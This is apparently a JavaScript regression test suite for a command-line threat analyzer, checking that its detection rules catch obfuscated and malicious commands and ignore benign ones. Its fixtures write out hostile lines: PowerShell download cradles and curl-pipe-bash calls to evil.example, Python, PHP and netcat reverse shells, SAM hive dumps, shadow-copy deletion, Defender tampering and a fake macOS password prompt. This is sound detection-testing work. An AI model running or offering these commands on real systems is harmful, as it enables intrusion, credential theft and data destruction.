'use strict';
/**
 * Command Line Analyzer audit regressions (docs/AUDIT-0.6.2.md CL-1..CL-3,
 * plus the analyzer performance bound). Runs against the REAL popup.js via
 * tests/popup_harness.js.
 *
 * Run with: node tests/verify_cmdline_audit.js
 */

const assert = require('assert');
const zlib = require('zlib');
const path = require('path');
const { loadPopupToolkit } = require('./popup_harness.js');

let passed = 0;
let failed = 0;

function test(name, fn) {
  return Promise.resolve()
    .then(fn)
    .then(() => { console.log('[PASS]', name); passed++; })
    .catch((e) => { console.error('[FAIL]', name); console.error('  ', e.message); failed++; });
}

const u16 = (s) => Buffer.from(s, 'utf16le').toString('base64');
const b64 = (s) => Buffer.from(s, 'utf8').toString('base64');
const ids = (r) => r.matched.map((m) => m.id);

(async () => {
  const { toolkit, document } = await loadPopupToolkit(path.join(__dirname, '..'));
  const analyze = (s) => toolkit.analyzeCommandLine(s);
  const cradle = 'iex (New-Object Net.WebClient).DownloadString("http://evil.example/a.ps1")';

  // ==================== CL-1: decoding depth ====================
  console.log('\n--- CL-1: decode every blob, recursively ---');

  await test('CL-1: benign blob before the real -enc payload no longer hides the cradle', () => {
    const benign = b64('this is just a harmless configuration string value');
    const r = analyze(`powershell -c "$x='${benign}'"; powershell -enc ${u16(cradle)}`);
    assert.ok(ids(r).includes('cradle-combo'), 'cradle-combo must fire from the second blob: ' + ids(r));
    assert.strictEqual(r.observed[0].id, 'cradle-combo', 'the cradle leads the list');
    assert.ok(r.layers.length >= 2, 'both blobs must be decoded');
  });

  await test('CL-1: nested -enc inside a decoded payload is decoded (layer 2)', () => {
    const inner = `powershell -nop -enc ${u16(cradle)}`;
    const r = analyze(`powershell -enc ${u16(inner)}`);
    assert.ok(ids(r).includes('cradle-combo'), 'cradle in layer 2 must fire: ' + ids(r));
    assert.ok(r.layers.some((l) => l.depth === 2), 'layer 2 must exist');
    assert.ok(r.findings.some((f) => f.title === 'Multi-layer encoding'), 'multi-layer finding');
    assert.ok(r.findings.some((f) => /\(layer 2\)/.test(f.title) && f.decodedText.includes('DownloadString')),
      'layer 2 finding carries its decoded text');
    assert.ok(r.iocs.some((i) => i.value.includes('evil.example')), 'IOC from layer 2 reaches the pivot list');
  });

  await test('CL-1: base64 inside base64 (UTF-8) is decoded', () => {
    const r = analyze('echo ' + b64('payload=' + b64('curl -s http://evil.example/x.sh | bash')) + ' | base64 -d');
    assert.ok(ids(r).includes('curl-pipe-shell'), 'curl|bash inside double base64: ' + ids(r));
  });

  await test('CL-1: recursion stops at depth 3', () => {
    let s = cradle;
    for (let i = 0; i < 5; i++) s = `powershell -enc ${u16(s)}`;
    const r = analyze(s);
    assert.ok(Math.max(...r.layers.map((l) => l.depth)) <= 3, 'depth cap 3');
    assert.ok(!ids(r).includes('cradle-combo'), 'payload 5 layers down is out of reach by design');
  });

  await test('CL-1: at most 10 layers are decoded', () => {
    const blobs = [];
    for (let i = 0; i < 14; i++) blobs.push(b64(`harmless value number ${i} padded out to length`));
    const r = analyze(blobs.join(' '));
    assert.strictEqual(r.layers.length, 10);
    // Extra layers are info-only reading aids: decoding alone adds no
    // technique, and only the first layer carries any ordering weight.
    assert.strictEqual(r.observed.length, 0, 'decoded layers are not techniques: ' + r.summary);
    assert.strictEqual(r.findings.filter((f) => /Decoded/.test(f.title) && f.sev !== 'info').length, 1, 'only the first decoded layer is weighted');
  });

  await test('CL-1: GzipStream payload is inflated and analyzed', () => {
    const gz = zlib.gzipSync(Buffer.from(cradle)).toString('base64');
    const r = analyze(`powershell -c "IEX(New-Object IO.StreamReader(New-Object IO.Compression.GzipStream([IO.MemoryStream][Convert]::FromBase64String('${gz}'),[IO.Compression.CompressionMode]::Decompress))).ReadToEnd()"`);
    assert.ok(r.findings.some((f) => f.title === 'Decompressed Base64 payload (gzip)'), 'gzip layer finding');
    assert.ok(ids(r).includes('cradle-combo'), 'cradle inside gzip must fire: ' + ids(r));
  });

  await test('CL-1: DeflateStream (raw deflate) payload is inflated and analyzed', () => {
    const big = cradle + '; ' + 'Write-Output "padding line for dynamic huffman"; '.repeat(20);
    const df = zlib.deflateRawSync(Buffer.from(big)).toString('base64');
    const r = analyze(`sal a New-Object;iex(a IO.StreamReader((a IO.Compression.DeflateStream([IO.MemoryStream][Convert]::FromBase64String('${df}'),[IO.Compression.CompressionMode]::Decompress)),[Text.Encoding]::ASCII)).ReadToEnd()`);
    assert.ok(r.findings.some((f) => f.title === 'Decompressed Base64 payload (deflate)'), 'deflate layer finding');
    assert.ok(ids(r).includes('cradle-combo'), 'cradle inside deflate must fire: ' + ids(r));
  });

  await test('CL-1: inflater round-trips stored, fixed and dynamic blocks', () => {
    const text = 'The quick brown fox jumps over the lazy dog. '.repeat(200);
    for (const level of [0, 1, 9]) {
      const raw = zlib.deflateRawSync(Buffer.from(text), { level });
      const out = toolkit._cmdlineInflate(Uint8Array.from(raw), 'raw', 1 << 20);
      assert.strictEqual(Buffer.from(out).toString(), text, 'level ' + level);
    }
    const zl = zlib.deflateSync(Buffer.from(text));
    assert.strictEqual(Buffer.from(toolkit._cmdlineInflate(Uint8Array.from(zl), 'zlib', 1 << 20)).toString(), text);
    const capped = toolkit._cmdlineInflate(Uint8Array.from(zlib.deflateRawSync(Buffer.from(text))), 'raw', 100);
    assert.strictEqual(capped.length, 100, 'output cap respected');
    assert.strictEqual(toolkit._cmdlineInflate(Uint8Array.from([0xff, 0xff, 0xff]), 'raw', 100), null, 'garbage -> null');
  });

  await test('CL-1: [char] code arrays and -join are decoded', () => {
    const codes = [...'iex (New-Object Net.WebClient).DownloadString("http://evil.example/c")'].map((c) => c.charCodeAt(0));
    const r1 = analyze(`powershell -c "& ([char[]](${codes.join(',')}) -join '')"`);
    assert.ok(r1.findings.some((f) => f.title === 'Decoded char-code string'), 'char array decoded');
    assert.ok(ids(r1).includes('cradle-combo'), 'cradle in char array: ' + ids(r1));
    const r2 = analyze(`powershell -c "& ([char]0x69+[char]0x65+[char]0x78+[char]0x20+[char]0x28)"`);
    assert.ok(r2.layers.some((l) => l.kind === 'charcode' && l.decoded.startsWith('iex (')), '[char]+ chain decoded');
  });

  await test('CL-1: \\x hex escape runs are decoded', () => {
    const hex = [...'curl -s http://evil.example/h | sh'].map((c) => '\\x' + c.charCodeAt(0).toString(16).padStart(2, '0')).join('');
    const r = analyze(`bash -c "$(printf '${hex}')"`);
    assert.ok(ids(r).includes('curl-pipe-shell'), 'curl|sh in hex escapes: ' + ids(r));
  });

  await test('CL-1: each decoded layer renders escaped in the UI', () => {
    const r = analyze(`powershell -enc ${u16('Write-Host "<img src=x onerror=alert(1)>" ; ' + cradle)}`);
    toolkit._renderCommandLineResults(r);
    const html = document.getElementById('cmdLineResults').innerHTML;
    assert.ok(html.includes('&lt;img src=x onerror=alert(1)&gt;'), 'decoded text is escaped');
    assert.ok(!html.includes('<img src=x'), 'no raw markup from the payload');
    assert.ok(html.includes('via decoded layer 1'), 'rule hits from a layer say where they came from');
  });

  // ==================== CL-2: rule coverage ====================
  console.log('\n--- CL-2: rule coverage (positive + negative per rule) ---');

  const cases = [
    ['rundll32-userdir', 'rundll32.exe C:\\Users\\Public\\x.dll,DllRegisterServer', 'rundll32.exe C:\\Windows\\System32\\shell32.dll,Control_RunDLL desk.cpl'],
    ['rundll32-userdir', 'rundll32 "%APPDATA%\\upd\\a.dat",Start', 'rundll32.exe printui.dll,PrintUIEntry /il'],
    ['rundll32-userdir', 'rundll32.exe c:\\windows\\x.dll,#1', 'rundll32.exe user32.dll,LockWorkStation'],
    ['shadow-delete', 'wmic shadowcopy delete', 'wmic shadowcopy list brief'],
    ['shadow-delete', 'vssadmin resize shadowstorage /for=c: /on=c: /maxsize=401MB', 'vssadmin list shadowstorage'],
    ['shadow-delete', 'bcdedit /set {default} bootstatuspolicy ignoreallfailures', 'bcdedit /enum'],
    ['eventlog-clear', 'wevtutil cl Security', 'wevtutil qe Security /c:5 /f:text'],
    ['ntds-ifm', 'ntdsutil "ac i ntds" "ifm" "create full c:\\temp" q q', 'ntdsutil "metadata cleanup" q'],
    ['reg-hive-dump', 'reg save HKLM\\SAM C:\\temp\\sam.save', 'reg export HKLM\\SOFTWARE\\Corp corp.reg'],
    ['reg-hive-dump', 'reg.exe save hklm\\system sys.hiv', 'reg query HKLM\\SYSTEM\\CurrentControlSet\\Services'],
    ['defender-tamper', 'powershell Set-MpPreference -DisableRealtimeMonitoring $true', 'powershell Set-MpPreference -DisableRealtimeMonitoring $false'],
    ['defender-tamper', 'Add-MpPreference -ExclusionPath C:\\', 'Get-MpPreference | select Exclusion*'],
    ['defender-tamper', 'sc stop WinDefend', 'sc query WinDefend'],
    ['remote-service-exec', 'psexec.exe \\\\10.0.0.5 -s -d cmd.exe /c c:\\x.exe', 'psexec -h'],
    ['remote-service-exec', 'sc \\\\fileserver01 create upd binPath= c:\\x.exe', 'sc create upd binPath= "C:\\Program Files\\Corp\\svc.exe"'],
    ['rclone-exfil', 'rclone.exe copy C:\\data mega:exfil --config c.conf', 'rclone copy C:\\data D:\\backup'],
    ['rclone-exfil', 'rclone sync /srv s3:bucket/x', 'rclone ls remote:'],
    ['mavinject-inject', 'mavinject.exe 4242 /INJECTRUNNING C:\\x.dll', 'mavinject.exe /?'],
    ['lolbin-uninstall-trick', 'C:\\Windows\\Microsoft.NET\\Framework\\v4.0.30319\\InstallUtil.exe /logfile= /LogToConsole=false /U a.dll', 'installutil MyService.exe'],
    ['msbuild-proxy', 'msbuild.exe C:\\Users\\Public\\payload.xml', 'msbuild MySolution.sln /p:Configuration=Release'],
    ['localgroup-admin-add', 'net localgroup administrators hacker /add', 'net localgroup administrators'],
    ['ad-discovery', 'nltest /domain_trusts', 'nltest /sc_query:corp.local'],
    ['ad-discovery', 'AdFind.exe -f "objectcategory=computer"', 'Find-Module ADFindTools'],
    ['ad-discovery', 'dsquery * -filter "(objectClass=trustedDomain)" -attr *', 'dsquery user -name bob'],
    ['credential-manager-enum', 'cmdkey /list', 'cmdkey /add:server /user:bob'],
    ['perm-everyone-full', 'icacls C:\\ /grant Everyone:F /T /C /Q', 'icacls C:\\data /grant Admins:R'],
    ['perm-everyone-full', 'icacls "D:\\share" /grant Everyone:(OI)(CI)F', 'icacls D:\\share /grant Everyone:(OI)(CI)RX'],
    ['hide-file-attrib', 'attrib +h +s C:\\ProgramData\\x.exe', 'attrib -r notes.txt'],
    ['usn-journal-delete', 'fsutil usn deletejournal /d C:', 'fsutil usn queryjournal C:'],
    ['interp-reverse-shell', 'python3 -c "import pty;pty.spawn(\'/bin/bash\')"', 'python3 -m http.server 8000'],
    ['interp-reverse-shell', 'python -c \'import socket,subprocess,os;s=socket.socket();s.connect(("10.0.0.1",4444));os.dup2(s.fileno(),0);subprocess.call(["/bin/sh","-i"])\'', 'python -c "import socket; print(socket.gethostname())"'],
    ['interp-reverse-shell', 'php -r \'$s=fsockopen("10.0.0.1",4444);exec("/bin/sh -i <&3 >&3 2>&3");\'', 'php -r \'echo phpversion();\''],
    ['reverse-shell-tcp', 'ncat 10.0.0.1 4444 --exec /bin/bash', 'ncat -l 8080'],
    ['reverse-shell-tcp', 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.0.0.1 4444 >/tmp/f', 'mkfifo /tmp/logpipe'],
    ['ssh-tunnel', 'ssh -R 9000:localhost:22 a@b.com', 'ssh user@host.example.com'],
    ['ssh-tunnel', 'ssh -NfD 1080 user@jump.example.com', 'ssh -L 8080:localhost:80 user@host'],
    ['crypto-miner', 'xmrig --donate-level 1 -o pool.minexmr.com:4444 -u 44AFF', 'top -o %CPU'],
    ['crypto-miner', './x -o stratum+tcp://pool.example.com:3333 -u w', 'curl -o file.tgz https://example.com/x.tgz'],
    ['sudoers-write', 'echo "x ALL=(ALL) NOPASSWD:ALL" >> /etc/sudoers', 'sudo cat /etc/sudoers'],
    ['sudoers-write', 'echo "x ALL=(ALL) NOPASSWD:ALL" | tee /etc/sudoers.d/x', 'visudo -c'],
    ['ld-preload-file', 'echo /tmp/x.so > /etc/ld.so.preload', 'cat /etc/ld.so.preload'],
    ['ld-preload-env', 'export LD_PRELOAD=/tmp/x.so', 'echo $LD_LIBRARY_PATH'],
    ['setuid-bit', 'chmod u+s /bin/bash', 'chmod g+s /srv/shared'],
    ['setuid-bit', 'chmod 4755 /tmp/sh', 'chmod 755 deploy.sh'],
    ['setcap-priv', 'setcap cap_setuid+ep /usr/bin/python3', 'setcap cap_net_bind_service=+ep /usr/bin/node'],
    ['firewall-disable', 'iptables -F', 'iptables -L -n'],
    ['firewall-disable', 'ufw disable', 'ufw status verbose'],
    ['security-agent-stop', 'systemctl disable --now falcon-sensor', 'systemctl status falcon-sensor'],
    ['security-agent-stop', 'setenforce 0', 'getenforce'],
    ['macos-launch-persist', 'launchctl load ~/Library/LaunchAgents/com.apple.upd.plist', 'launchctl list'],
    ['macos-launch-persist', 'launchctl bootstrap system /Library/LaunchDaemons/com.x.plist', 'launchctl print system'],
    ['gatekeeper-bypass', 'xattr -d com.apple.quarantine /tmp/x.app', 'xattr -l /tmp/x.app'],
    ['gatekeeper-bypass', 'sudo spctl --master-disable', 'spctl --status'],
    ['macos-sip-disable', 'csrutil disable', 'csrutil status'],
    ['osascript-abuse', 'osascript -e \'display dialog "macOS needs your password" default answer "" with hidden answer\'', 'osascript -e \'display notification "Build done"\''],
    ['osascript-abuse', 'osascript -e \'do shell script "id" with administrator privileges\'', 'osascript -e \'tell application "Finder" to activate\''],
    ['keychain-access', 'security find-generic-password -wa Chrome', 'security list-keychains'],
    ['keychain-access', 'security dump-keychain -d login.keychain', 'security find-certificate -a -p'],
    ['dscl-admin-create', 'dscl . -create /Users/hacker UniqueID 501', 'dscl . -read /Users/bob'],
    ['dscl-admin-create', 'dscl . -append /Groups/admin GroupMembership hacker', 'dscl . -list /Groups'],
  ];
  for (const [id, pos, neg] of cases) {
    await test(`CL-2: ${id} fires on "${pos.slice(0, 60)}" and not on "${neg.slice(0, 50)}"`, () => {
      const rp = analyze(pos);
      assert.ok(ids(rp).includes(id), `${id} must fire; got ${ids(rp)}`);
      const hit = rp.matched.find((m) => m.id === id);
      assert.ok(hit.mitre && /^T\d{4}(\.\d{3})?$/.test(hit.mitre), 'MITRE id');
      assert.ok(hit.why && hit.why.length > 20, 'why text');
      assert.ok(['low', 'medium', 'high', 'critical'].includes(hit.sev), 'severity');
      const rn = analyze(neg);
      assert.ok(!ids(rn).includes(id), `${id} must not fire on the negative; got ${ids(rn)}`);
    });
  }

  await test('CL-2: net localgroup administrators /add is listed as Persistence, ahead of recon', () => {
    const r = analyze('net localgroup administrators hacker /add');
    assert.ok(r.matched.some((m) => m.id === 'localgroup-admin-add' && m.sev === 'high'));
    assert.strictEqual(r.observed[0].id, 'localgroup-admin-add');
    assert.strictEqual(r.groups[0].tactic, 'Persistence');
  });

  await test('CL-2: nltest /domain_trusts reaches medium discovery', () => {
    const r = analyze('nltest /domain_trusts');
    assert.ok(r.matched.some((m) => m.id === 'ad-discovery' && m.sev === 'medium'));
  });

  await test('CL-2: every rule id is unique', () => {
    const all = toolkit.CMDLINE_RULES.map((r) => r.id);
    assert.strictEqual(new Set(all).size, all.length, 'duplicate rule ids');
  });

  await test('CL-2: looksLikeCommandLine offers the analyzer for new tools', () => {
    for (const s of ['wevtutil cl Security', 'rclone copy C:\\x mega:y', 'osascript -e "do shell script"', 'launchctl load x.plist']) {
      assert.strictEqual(toolkit.looksLikeCommandLine(s), true, s);
    }
  });

  // ==================== CL-3: false positives ====================
  console.log('\n--- CL-3: false positives ---');

  await test('CL-3: invoke-expression inside a git commit message does not fire ps-iex', () => {
    const r = analyze('git commit -m "update powershell docs for invoke-expression section"');
    assert.ok(!ids(r).includes('ps-iex'), ids(r).join(','));
    assert.strictEqual(r.observed.length, 0, r.summary);
  });

  await test('CL-3: echo / Write-Host / grep quoted IEX text is inert', () => {
    for (const s of [
      'echo "never pipe into iex in production"',
      "Write-Host 'Do not use Invoke-Expression here'",
      'grep -rn "Invoke-Expression" ./scripts',
      'findstr /s /i "iex" *.ps1',
    ]) {
      assert.ok(!ids(analyze(s)).includes('ps-iex'), s);
    }
  });

  await test('CL-3: IEX outside the quotes, or echo piped into a shell, still fires', () => {
    assert.ok(ids(analyze('git commit -m "x" && iex (gc .\\a.ps1 -Raw)')).includes('ps-iex'), 'iex after git');
    assert.ok(ids(analyze('echo "iex (gc a.ps1)" | powershell -')).includes('ps-iex'), 'echo piped to powershell');
    assert.ok(ids(analyze('echo "Invoke-Expression $x" > run.ps1')).includes('ps-iex'), 'echo redirected into a script');
    assert.ok(ids(analyze('powershell -c "iex $payload"')).includes('ps-iex'), 'quoted iex as powershell argument');
  });

  // Former verdict bands, restated as what is observed: "clean" = nothing,
  // "review" = no high/critical rule and at most one medium technique.
  const reviewLevel = (r) => !r.observed.some((h) => h.sev === 'high' || h.sev === 'critical')
    && r.observed.filter((h) => h.sev === 'medium').length <= 1;

  await test('CL-3: -ExecutionPolicy Bypass -File in Program Files is one medium technique', () => {
    const r = analyze('powershell.exe -NoProfile -ExecutionPolicy Bypass -File C:\\Program Files\\Corp\\inventory.ps1');
    assert.strictEqual(r.observed.length, 1, r.summary);
    assert.ok(reviewLevel(r), r.summary);
  });

  await test('CL-3: benign corpus stays clean or review', () => {
    const corpus = [
      '"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe" --type=renderer --field-trial-handle=1234,i,4567890123456789012,9876543210987654321,262144 --variations-seed-version=20261201-180031.123000',
      'C:\\Windows\\CCM\\CcmExec.exe',
      'C:\\Windows\\CCM\\ccmsetup.exe /mp:sccm01.corp.local SMSSITECODE=P01',
      'winget install --id Git.Git -e --source winget',
      'msiexec /i "C:\\Program Files\\Corp\\Installers\\local.msi" /qn',
      'git clone https://github.com/example/repo.git && git checkout -b feature/x',
      'git log --oneline -20',
      'npm install --save-dev typescript@5',
      'docker run --rm -it -v /tmp/data:/data -p 8080:80 nginx:latest',
      'kubectl get pods -n kube-system -o wide',
      'kubectl exec -it web-0 -- /bin/sh',
      'ssh user@host.example.com',
      'ssh -i ~/.ssh/deploy.pem ubuntu@10.0.0.12',
      'curl -o file.tar.gz https://example.com/releases/file.tar.gz',
      'ipconfig /all',
      'python3 -m venv .venv && source .venv/bin/activate',
      'brew install jq',
      'chmod 755 build.sh',
    ];
    for (const s of corpus) {
      const r = analyze(s);
      assert.ok(reviewLevel(r), `"${s}" -> ${r.summary} [${ids(r)}] ${r.findings.map((f) => f.title)}`);
    }
  });

  // ==================== Performance ====================
  console.log('\n--- Performance ---');

  const bigInput = () => {
    const parts = [];
    const lines = ['powershell -nop -w hidden -c Get-Process', 'python socket socket rundll32 , ssh -o x', 'echo "iex" ; git commit -m "iex"',
      'rundll32 C:\\Windows\\a.dll,Run', 'certutil -hashfile a.bin SHA256', '"quoted" + "concat"'];
    let i = 0;
    while (parts.join('\n').length < 150 * 1024) parts.push(lines[i++ % lines.length]);
    parts.push('powershell -enc ' + u16(cradle + ' '.repeat(20000)));
    parts.push('A'.repeat(30 * 1024));
    return parts.join('\n');
  };

  await test('perf: rule pass + decoding on 200 KB finishes under 1 s', () => {
    const input = bigInput();
    assert.ok(input.length >= 200 * 1024 - 1, 'input is ~200 KB: ' + input.length);
    const realExtract = toolkit.extractIOCs;
    toolkit.extractIOCs = () => []; // WS extract owns extraction perf; time our own pass
    try {
      const t0 = Date.now();
      const r = analyze(input);
      const ms = Date.now() - t0;
      console.log(`   rule pass on ${Math.round(input.length / 1024)} KB: ${ms} ms`);
      assert.ok(ms < 1000, `took ${ms} ms`);
      assert.ok(r.findings.some((f) => f.title === 'Input truncated'), 'oversize input is truncated and says so');
    } finally {
      toolkit.extractIOCs = realExtract;
    }
    const t1 = Date.now();
    analyze(input);
    console.log(`   (info) full analyze incl. extractIOCs: ${Date.now() - t1} ms`);
  });

  await test('perf: pathological repetition of rule prefixes stays under 1 s', () => {
    const tokens = 'python perl socket rundll32 ssh -R osascript -e security xattr ntdsutil set-mppreference rclone copy mkfifo nc chmod attrib ';
    const input = tokens.repeat(Math.ceil(120 * 1024 / tokens.length)).slice(0, 120 * 1024);
    const realExtract = toolkit.extractIOCs;
    toolkit.extractIOCs = () => [];
    try {
      const t0 = Date.now();
      analyze(input);
      const ms = Date.now() - t0;
      console.log(`   pathological 120 KB: ${ms} ms`);
      assert.ok(ms < 1000, `took ${ms} ms`);
    } finally {
      toolkit.extractIOCs = realExtract;
    }
  });

  console.log('\nTest Summary:');
  console.log(`  Passed: ${passed}`);
  console.log(`  Failed: ${failed}`);
  process.exit(failed ? 1 : 0);
})();
